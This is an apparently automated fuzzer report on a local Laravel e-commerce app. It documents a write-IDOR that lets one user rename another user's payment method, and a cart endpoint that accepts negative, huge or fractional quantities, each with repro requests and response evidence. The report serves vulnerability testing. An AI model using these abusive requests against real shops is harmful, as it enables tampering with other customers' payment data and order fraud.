# Fuzzer report — liberu-ecommerce-ecommerce-laravel

- Run id: `20261202-235732`
- LLM: **enabled**
- Seed: `1337`

> **Black-box mode.** No answer key was supplied, so precision/recall/FP are not computed. Below are the findings the oracles confirmed with a live re-run — each is a real, reproducible effect, not a labelled hit.

## Confirmed findings per class

| class | confirmed |
|---|---|
| logic_param | 4 |
| write_idor | 1 |
| **total** | 5 |

## Vulnerable endpoints & candidate parameters

| class | endpoint | parameter / field | abusive value | oracle |
|---|---|---|---|---|
| write_idor | `POST /payment_methods/update/{id}` | `name` | `visa-victim-idorfuzz-idorfuzz-idorfuzz` | write_idor |
| logic_param | `POST http://localhost:9075/cart/add/1` | `quantity` | `-1` | invariant |
| logic_param | `POST http://localhost:9075/cart/add/1` | `quantity` | `-100` | invariant |
| logic_param | `POST http://localhost:9075/cart/add/1` | `quantity` | `-2147483648` | invariant |
| logic_param | `POST http://localhost:9075/cart/add/1` | `quantity` | `0.0001` | invariant |

## Confirmed findings (with evidence)

### write_idor — write-idor-3
- oracle: `write_idor`
- endpoint: `POST /payment_methods/update/{id}`
- candidate parameter/field: `name` = `visa-victim-idorfuzz-idorfuzz-idorfuzz`
- detail: attacker (attacker) changed victim's 'name' 'visa-victim-idorfuzz-idorfuzz' -> 'visa-victim-idorfuzz-idorfuzz-idorfuzz' at /payment_methods/update/1
- repro:
  1. As victim: GET /payment_methods/edit/1 -> 'name' = 'visa-victim-idorfuzz-idorfuzz'
  2. As attacker: POST /payment_methods/update/1 body={'name': 'visa-victim-idorfuzz-idorfuzz-idorfuzz'} (not the owner)
  3. As victim: GET /payment_methods/edit/1 -> 'name' = 'visa-victim-idorfuzz-idorfuzz-idorfuzz' = write-IDOR (attacker modified another user's object)
- evidence:

  ```json
  owner_baseline: {'status': 200, 'size': 197, 'body': {'id': 1, 'user_id': 4, 'name': 'visa-victim-idorfuzz-idorfuzz', 'details': '4111-xxxx', 'is_default': 0, 'created_at': '2026-12-03T04:52:13.000000Z', 'updated_at': '2026-12-03T04:57:21.000000Z', 'team_id': None}}
  attacker_write_request: {'method': 'POST', 'url': 'http://localhost:9075/payment_methods/update/1', 'identity': 'attacker', 'body': {'name': 'visa-victim-idorfuzz-idorfuzz-idorfuzz'}}
  attacker_write_response: {'status': 200, 'size': 206, 'body': {'id': 1, 'user_id': 4, 'name': 'visa-victim-idorfuzz-idorfuzz-idorfuzz', 'details': '4111-xxxx', 'is_default': 0, 'created_at': '2026-12-03T04:52:13.000000Z', 'updated_at': '2026-12-03T05:01:25.000000Z', 'team_id': None}}
  owner_readback_response: {'status': 200, 'size': 206, 'body': {'id': 1, 'user_id': 4, 'name': 'visa-victim-idorfuzz-idorfuzz-idorfuzz', 'details': '4111-xxxx', 'is_default': 0, 'created_at': '2026-12-03T04:52:13.000000Z', 'updated_at': '2026-12-03T05:01:25.000000Z', 'team_id': None}}
  ```

### logic_param — logic-2
- oracle: `invariant`
- endpoint: `POST http://localhost:9075/cart/add/1`
- candidate parameter/field: `quantity` = `-1`
- detail: invariant 'quantity >= 1' broken: server accepted quantity=-1 and completed the flow
- repro:
  1. POST /cart/add/1
  2. GET /cart
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9075/cart/add/1', 'identity': 'attacker', 'body': {'quantity': -1}}
  mutating_response: {'status': 200, 'size': 20256, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n    <meta charset="utf-8">\n    <meta name="viewport" content="width=device-width, initial-scale=1">\n    <meta name="csrf-token" content="rQuOMcQfpJLy7G6xbgzmSvVukV97QwOz4EpgLs0H">\n\n    <title>LiberuEcommerce</title>\n    <meta name="description" content="Your premier ecommerce destination">\n    <meta name="keyw…
  final_response: {'status': 200, 'size': 19914, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n    <meta charset="utf-8">\n    <meta name="viewport" content="width=device-width, initial-scale=1">\n    <meta name="csrf-token" content="rQuOMcQfpJLy7G6xbgzmSvVukV97QwOz4EpgLs0H">\n\n    <title>LiberuEcommerce</title>\n    <meta name="description" content="Your premier ecommerce destination">\n    <meta name="keyw…
  ```

### logic_param — logic-3
- oracle: `invariant`
- endpoint: `POST http://localhost:9075/cart/add/1`
- candidate parameter/field: `quantity` = `-100`
- detail: invariant 'quantity >= 1' broken: server accepted quantity=-100 and completed the flow
- repro:
  1. POST /cart/add/1
  2. GET /cart
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9075/cart/add/1', 'identity': 'attacker', 'body': {'quantity': -100}}
  mutating_response: {'status': 200, 'size': 20256, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n    <meta charset="utf-8">\n    <meta name="viewport" content="width=device-width, initial-scale=1">\n    <meta name="csrf-token" content="rQuOMcQfpJLy7G6xbgzmSvVukV97QwOz4EpgLs0H">\n\n    <title>LiberuEcommerce</title>\n    <meta name="description" content="Your premier ecommerce destination">\n    <meta name="keyw…
  final_response: {'status': 200, 'size': 19914, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n    <meta charset="utf-8">\n    <meta name="viewport" content="width=device-width, initial-scale=1">\n    <meta name="csrf-token" content="rQuOMcQfpJLy7G6xbgzmSvVukV97QwOz4EpgLs0H">\n\n    <title>LiberuEcommerce</title>\n    <meta name="description" content="Your premier ecommerce destination">\n    <meta name="keyw…
  ```

### logic_param — logic-4
- oracle: `invariant`
- endpoint: `POST http://localhost:9075/cart/add/1`
- candidate parameter/field: `quantity` = `-2147483648`
- detail: invariant 'quantity >= 1' broken: server accepted quantity=-2147483648 and completed the flow
- repro:
  1. POST /cart/add/1
  2. GET /cart
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9075/cart/add/1', 'identity': 'attacker', 'body': {'quantity': -2147483648}}
  mutating_response: {'status': 200, 'size': 20259, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n    <meta charset="utf-8">\n    <meta name="viewport" content="width=device-width, initial-scale=1">\n    <meta name="csrf-token" content="rQuOMcQfpJLy7G6xbgzmSvVukV97QwOz4EpgLs0H">\n\n    <title>LiberuEcommerce</title>\n    <meta name="description" content="Your premier ecommerce destination">\n    <meta name="keyw…
  final_response: {'status': 200, 'size': 19917, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n    <meta charset="utf-8">\n    <meta name="viewport" content="width=device-width, initial-scale=1">\n    <meta name="csrf-token" content="rQuOMcQfpJLy7G6xbgzmSvVukV97QwOz4EpgLs0H">\n\n    <title>LiberuEcommerce</title>\n    <meta name="description" content="Your premier ecommerce destination">\n    <meta name="keyw…
  ```

### logic_param — logic-5
- oracle: `invariant`
- endpoint: `POST http://localhost:9075/cart/add/1`
- candidate parameter/field: `quantity` = `0.0001`
- detail: invariant 'quantity >= 1' broken: server accepted quantity=0.0001 and completed the flow
- repro:
  1. POST /cart/add/1
  2. GET /cart
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9075/cart/add/1', 'identity': 'attacker', 'body': {'quantity': 0.0001}}
  mutating_response: {'status': 200, 'size': 20259, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n    <meta charset="utf-8">\n    <meta name="viewport" content="width=device-width, initial-scale=1">\n    <meta name="csrf-token" content="rQuOMcQfpJLy7G6xbgzmSvVukV97QwOz4EpgLs0H">\n\n    <title>LiberuEcommerce</title>\n    <meta name="description" content="Your premier ecommerce destination">\n    <meta name="keyw…
  final_response: {'status': 200, 'size': 19917, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n    <meta charset="utf-8">\n    <meta name="viewport" content="width=device-width, initial-scale=1">\n    <meta name="csrf-token" content="rQuOMcQfpJLy7G6xbgzmSvVukV97QwOz4EpgLs0H">\n\n    <title>LiberuEcommerce</title>\n    <meta name="description" content="Your premier ecommerce destination">\n    <meta name="keyw…
  ```
